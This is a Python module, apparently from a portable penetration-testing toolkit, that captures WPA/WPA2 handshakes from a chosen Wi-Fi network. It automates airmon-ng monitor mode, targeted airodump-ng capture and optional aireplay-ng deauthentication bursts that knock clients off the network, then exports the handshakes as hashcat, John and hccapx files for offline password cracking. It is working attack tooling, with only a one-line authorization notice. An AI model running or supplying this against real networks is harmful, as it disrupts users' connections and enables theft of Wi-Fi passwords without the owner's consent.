"""SCALPEL: targeted WPA/WPA2 handshake capture.

This is a native CINDER port of the Pineapple Pager payload by sinXne0.  The Pager version
uses firmware helpers (``PINEAPPLE_EXAMINE_BSSID``, ``WIFI_PCAP_START`` and
``DEAUTH_CLIENT``); this module drives the standard Linux tools that are present
in the CINDER image instead:

* ``airmon-ng`` creates/removes the monitor interface and locks the channel.
* ``airodump-ng`` records only the selected BSSID.
* ``aireplay-ng`` optionally sends a scoped deauth burst in active mode.
* ``wpapcap2john``/``hcxpcapngtool`` verify and export the captured handshake.

The internal CardputerZero radio advertises managed/AP/IBSS only, so SCALPEL
reports a hardware limitation unless a monitor-capable adapter is attached.
"""

from __future__ import annotations

import datetime as dt
import os
import re
import subprocess
import threading
import time
from dataclasses import dataclass
from pathlib import Path

from . import hctools, radio, wifi
from .capability import run, tool

ACTIVE_TIMEOUT = 120
PASSIVE_TIMEOUT = 360
DEAUTH_INTERVAL = 6
PASSIVE_CHECK_INTERVAL = 5
MAX_DEAUTH = 10
BSSID_RE = re.compile(r"^[0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5}$")


def handshake_dir(data_root: Path) -> Path:
    """Standard loot path for every capture and export."""
    return Path(data_root) / "loot" / "handshakes"


@dataclass
class Target:
    ssid: str
    bssid: str
    channel: str
    security: str
    signal: int = 0
    clients: int = 0

    @property
    def display(self) -> str:
        return f"{wifi.signal_bar(self.signal)} {self.ssid or '<hidden>'}"

    @property
    def detail(self) -> str:
        return f"ch{self.channel} {self.security or 'open'} {self.signal}%"


def security_supported(security: str) -> tuple[bool, str]:
    """Return whether a scan security string can produce a WPA-PSK handshake."""
    value = (security or "").strip().upper()
    if not value or any(word in value for word in ("OPEN", "NONE", "--")):
        return False, "open network has no handshake"
    if "WEP" in value:
        return False, "WEP is not a WPA handshake"
    if any(word in value for word in ("WPA3", "SAE", "OWE")) or re.search(r"WPA\d*/3", value):
        return False, "WPA3/SAE/OWE has no crackable PSK handshake"
    if any(word in value for word in ("EAP", "802.1X", "ENTERPRISE")):
        return False, "enterprise authentication is not PSK"
    if "WPA" in value:
        return True, "WPA/WPA2-PSK"
    return False, f"unknown security type ({security})"


def monitor_interfaces() -> list[str]:
    """Interfaces whose own phy advertises monitor mode."""
    result: list[str] = []
    seen: dict[str, bool] = {}
    for iface in wifi.interfaces():
        rc, out, _ = run(["iw", "dev", iface, "info"], timeout=3)
        if rc != 0:
            continue
        match = re.search(r"wiphy\s+(\d+)", out)
        if not match:
            continue
        phy = f"phy{match.group(1)}"
        if phy not in seen:
            rc, phy_out, _ = run(["iw", "phy", phy, "info"], timeout=4)
            seen[phy] = bool(rc == 0 and re.search(r"(?m)^\s*\*\s*monitor\s*$", phy_out))
        if seen[phy]:
            result.append(iface)
    return result


def monitor_status() -> tuple[bool, str]:
    """Human-readable answer for the Wi-Fi menu and the SCALPEL screen."""
    capable = monitor_interfaces()
    if capable:
        return True, "monitor-capable: " + ", ".join(capable)
    ifaces = wifi.interfaces()
    if not ifaces:
        return False, "no wireless interface found"
    return False, (f"{ifaces[0]} is managed/AP/IBSS only; attach a monitor-capable "
                   "USB adapter for SCALPEL")


def cached_targets() -> list[Target]:
    """WPA/WPA2-PSK targets from the existing scan cache (no new probe)."""
    targets: list[Target] = []
    for row in wifi.cached_networks():
        ok, _ = security_supported(row.security)
        if ok:
            targets.append(Target(row.ssid, row.bssid, row.channel, row.security,
                                  row.signal, 0))
    return targets


def sim_targets() -> list[Target]:
    return [
        Target("FIELD-LAB", "02:11:22:33:44:55", "6", "WPA2", 82, 2),
        Target("cinder-demo", "02:aa:bb:cc:dd:ee", "11", "WPA2", 61, 1),
    ]


def parse_airmon_interface(text: str, before: set[str], after: set[str]) -> str:
    """Find the monitor interface in ``airmon-ng start`` output or iw diff."""
    patterns = (
        r"monitor mode vif enabled for .*? on \[(?:phy\d+)\]([^\s\)]+)",
        r"monitor mode enabled on ([^\s\)]+)",
        r"monitor mode vif enabled for .*? on ([^\s\)]+)",
    )
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            return match.group(1)
    new = [name for name in sorted(after - before) if "mon" in name]
    if new:
        return new[0]
    for name in sorted(after):
        if "mon" in name:
            return name
    return ""


def build_airodump_argv(mon: str, target: Target, prefix: Path) -> list[str]:
    argv = [
        "airodump-ng",
        "--bssid", target.bssid,
        "--write", str(prefix),
        "--output-format", "pcap,csv",
        "--write-interval", "1",
    ]
    if target.channel:
        argv += ["--channel", str(target.channel)]
    return argv + [mon]


def build_deauth_argv(mon: str, target: Target, client: str = "") -> list[str]:
    argv = ["aireplay-ng", "--deauth", "1", "-a", target.bssid]
    if client:
        argv += ["-c", client]
    return argv + [mon]


def start_monitor(iface: str, channel: str, job) -> str:
    before = set(wifi.interfaces())
    job.log(f"$ airmon-ng start {iface} {channel}")
    rc, out, err = run(["airmon-ng", "start", iface, str(channel)], timeout=25)
    text = ((out or "") + "\n" + (err or "")).strip()
    for line in text.splitlines():
        if line.strip():
            job.log(line.rstrip())
    if rc != 0:
        job.log(f"!airmon-ng exited {rc}")
    after = set(wifi.interfaces())
    mon = parse_airmon_interface(text, before, after)
    if not mon and iface in after:
        rc, info, _ = run(["iw", "dev", iface, "info"], timeout=3)
        if rc == 0 and "type monitor" in info:
            mon = iface
    if mon:
        job.log(f"+ monitor interface {mon}")
    else:
        job.log("!no monitor interface was created")
    return mon


def stop_monitor(mon: str, original: str, job) -> None:
    if mon:
        if mon != original:
            job.log(f"$ airmon-ng stop {mon}")
            rc, out, err = run(["airmon-ng", "stop", mon], timeout=25)
            text = ((out or "") + "\n" + (err or "")).strip()
            for line in text.splitlines():
                if line.strip():
                    job.log(line.rstrip())
            if rc != 0:
                job.log(f"!airmon-ng stop exited {rc}")
        else:
            run(["iw", "dev", mon, "set", "type", "managed"], timeout=8)
    run(["ip", "link", "set", original, "up"], timeout=8)
    job.log(f"+ restored {original} to managed mode")


def _tool_path(name: str, *fallbacks: str) -> str:
    found = tool(name)
    if found:
        return found
    for path in fallbacks:
        if Path(path).exists():
            return path
    return ""


def _read_capture(prefix: Path) -> list[Path]:
    return sorted(prefix.parent.glob(prefix.name + "-*"))


def _handshake_in_capture(path: Path) -> bool:
    """Use wpapcap2john to test for a complete EAPOL handshake."""
    john = _tool_path("wpapcap2john", "/usr/sbin/wpapcap2john", "/usr/bin/wpapcap2john")
    if not john:
        return False
    _rc, out, err = run([john, str(path)], timeout=25)
    text = (out or "") + "\n" + (err or "")
    return "$WPAPSK$" in text or "WPA*01*" in text


def find_handshake(prefix: Path) -> tuple[Path | None, str]:
    for path in _read_capture(prefix):
        if path.suffix.lower() not in (".cap", ".pcap"):
            continue
        if _handshake_in_capture(path):
            return path, "wpapcap2john"
    return None, ""


def export_handshake(capture: Path, job) -> list[Path]:
    """Write hashcat/John-friendly files next to the raw capture."""
    exports: list[Path] = []
    hcx = _tool_path("hcxpcapngtool", "/usr/bin/hcxpcapngtool")
    if hcx:
        out = capture.with_suffix(".22000")
        rc, stdout, stderr = run([hcx, "-o", str(out), str(capture)], timeout=40)
        for line in (stdout + "\n" + stderr).splitlines():
            if line.strip():
                job.log(line.rstrip())
        if rc == 0 and out.exists() and out.stat().st_size:
            info = hctools.inspect_hash_file(out)
            job.log(f"+ hashcat 22000 {out} ({hctools.format_summary(info)})")
            if info.get("needs_hashcat8"):
                version, _line, _error = hctools.parse_tool_version("hashcat")
                if version and not hctools.hashcat_supports_ft(version):
                    job.log(f"! WPA*03/WPA*04 need hashcat 8+ "
                            f"(found {hctools.version_text(version)})")
                else:
                    job.log("! FT-PSK hashes (WPA*03/WPA*04) require hashcat 8+")
            exports.append(out)
    john = _tool_path("wpapcap2john", "/usr/sbin/wpapcap2john", "/usr/bin/wpapcap2john")
    if john:
        rc, stdout, stderr = run([john, str(capture)], timeout=30)
        if rc == 0 and ("$WPAPSK$" in stdout or "WPA*01*" in stdout):
            out = capture.with_suffix(".john")
            out.write_text(stdout, encoding="utf-8")
            try:
                os.chmod(out, 0o600)
            except OSError:
                pass
            exports.append(out)
            job.log(f"+ john hash {out}")
    aircrack = _tool_path("aircrack-ng", "/usr/bin/aircrack-ng")
    if aircrack:
        # aircrack-ng -j <prefix> appends .hccapx itself.
        prefix = capture.with_suffix("")
        rc, stdout, stderr = run([aircrack, "-j", str(prefix), str(capture)], timeout=40)
        out = prefix.with_suffix(".hccapx")
        if not out.exists() and prefix.exists():
            out = prefix
        if rc == 0 and out.exists() and out.stat().st_size:
            try:
                os.chmod(out, 0o600)
            except OSError:
                pass
            exports.append(out)
            job.log(f"+ hccapx {out}")
    for path in exports:
        try:
            os.chmod(path, 0o600)
        except OSError:
            pass
    return exports


def _pump(pipe, job) -> None:
    try:
        for line in iter(pipe.readline, ""):
            if line:
                job.log(line.rstrip())
    except (OSError, ValueError):
        pass


def capture(target: Target, mode: str, out_dir: Path, job,
            timeout: float | None = None, client: str = "") -> Path | None:
    """Capture a handshake for one target, holding the radio lease."""
    held = radio.acquire("scalpel")
    if not held.ok:
        job.log(f"!radio busy with {held.holder}")
        return None
    try:
        return _capture(target, mode, out_dir, job, timeout=timeout,
                        client=client)
    finally:
        radio.release("scalpel")


def _capture(target: Target, mode: str, out_dir: Path, job,
             timeout: float | None = None, client: str = "") -> Path | None:
    """Capture a handshake for one target.  Returns the raw capture path."""
    ok, why = security_supported(target.security)
    if not ok:
        job.log("!" + why)
        return None
    if not BSSID_RE.match(target.bssid):
        job.log(f"!invalid BSSID {target.bssid!r}")
        return None
    if not str(target.channel).isdigit():
        job.log(f"!invalid channel {target.channel!r}")
        return None

    capable, detail = monitor_status()
    if not capable:
        job.log("!" + detail)
        return None

    out_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
    try:
        os.chmod(out_dir, 0o700)
    except OSError:
        pass
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    prefix = out_dir / f"scalpel-{stamp}-{target.bssid.replace(':', '')}"
    if mode == "active":
        limit = float(timeout or ACTIVE_TIMEOUT)
        interval = DEAUTH_INTERVAL
    else:
        limit = float(timeout or PASSIVE_TIMEOUT)
        interval = PASSIVE_CHECK_INTERVAL

    job.log("# SCALPEL")
    job.log(f"target  {target.ssid or '<hidden>'}  {target.bssid}")
    job.log(f"channel {target.channel}  mode {mode.upper()}  security {target.security}")
    job.log(f"output  {prefix}")
    job.log("Authorized testing only. Stop with esc at any time.")

    capable_ifaces = monitor_interfaces()
    iface = radio.monitor_iface() or (capable_ifaces[0] if capable_ifaces
                                      else wifi.interfaces()[0])
    mon = start_monitor(iface, target.channel, job)
    if not mon:
        stop_monitor("", iface, job)
        return None

    cap_proc = None
    started = time.monotonic()
    found: Path | None = None
    try:
        argv = build_airodump_argv(mon, target, prefix)
        job.log("$ " + " ".join(argv))
        try:
            cap_proc = subprocess.Popen(
                argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                stdin=subprocess.DEVNULL, text=True, bufsize=1, errors="replace",
                start_new_session=True,
            )
        except OSError as exc:
            job.log(f"!airodump-ng: {exc}")
            return None
        if cap_proc.stdout is not None:
            threading.Thread(target=_pump, args=(cap_proc.stdout, job), daemon=True).start()

        burst = 0
        while not job.cancel_event.is_set():
            elapsed = time.monotonic() - started
            if elapsed >= limit:
                job.log(f"!no handshake within {int(limit)}s")
                break
            if mode == "active" and burst >= MAX_DEAUTH:
                job.log(f"!max deauth bursts ({MAX_DEAUTH}) reached")
                break
            if mode == "active":
                burst += 1
                deauth = build_deauth_argv(mon, target, client)
                job.log("$ " + " ".join(deauth))
                rc, out, err = run(deauth, timeout=10)
                text = ((out or "") + "\n" + (err or "")).strip()
                for line in text.splitlines():
                    if line.strip():
                        job.log(line.rstrip())
                job.log(f"+ deauth burst {burst}/{MAX_DEAUTH}")
                if rc != 0:
                    job.log(f"!aireplay-ng exited {rc}")
            job.progress(min(1.0, elapsed / limit), f"{int(elapsed)}s / {int(limit)}s")
            found, detector = find_handshake(prefix)
            if found:
                job.log(f"+ handshake found by {detector}: {found}")
                break
            deadline = time.monotonic() + interval
            while time.monotonic() < deadline and not job.cancel_event.is_set():
                time.sleep(0.2)
    finally:
        if cap_proc is not None:
            try:
                cap_proc.terminate()
                cap_proc.wait(timeout=4)
            except (OSError, subprocess.TimeoutExpired):
                try:
                    cap_proc.kill()
                except OSError:
                    pass
            try:
                if cap_proc.stdout is not None:
                    cap_proc.stdout.close()
            except OSError:
                pass
        stop_monitor(mon, iface, job)

    if job.cancel_event.is_set():
        job.log("!cancelled by operator")
        return None

    if found is None:
        found, detector = find_handshake(prefix)
    if found is None:
        job.log("!no handshake captured")
        job.progress(1.0, "no handshake")
        return None

    for path in out_dir.glob(prefix.name + "*"):
        try:
            if path.is_file() and not path.is_symlink():
                os.chmod(path, 0o600)
        except OSError:
            pass
    export_handshake(found, job)
    job.log(f"+ raw capture {found}")
    job.progress(1.0, "handshake captured")
    return found


def handshake_files(out_dir: Path) -> list[Path]:
    try:
        return sorted(p for p in out_dir.rglob("*") if p.is_file())
    except OSError:
        return []


def human_size(path: Path) -> str:
    try:
        size = path.stat().st_size
    except OSError:
        return "?"
    for unit in ("B", "KB", "MB", "GB"):
        if size < 1024 or unit == "GB":
            return f"{size:.0f}{unit}" if unit == "B" else f"{size:.1f}{unit}"
        size /= 1024
    return str(size)
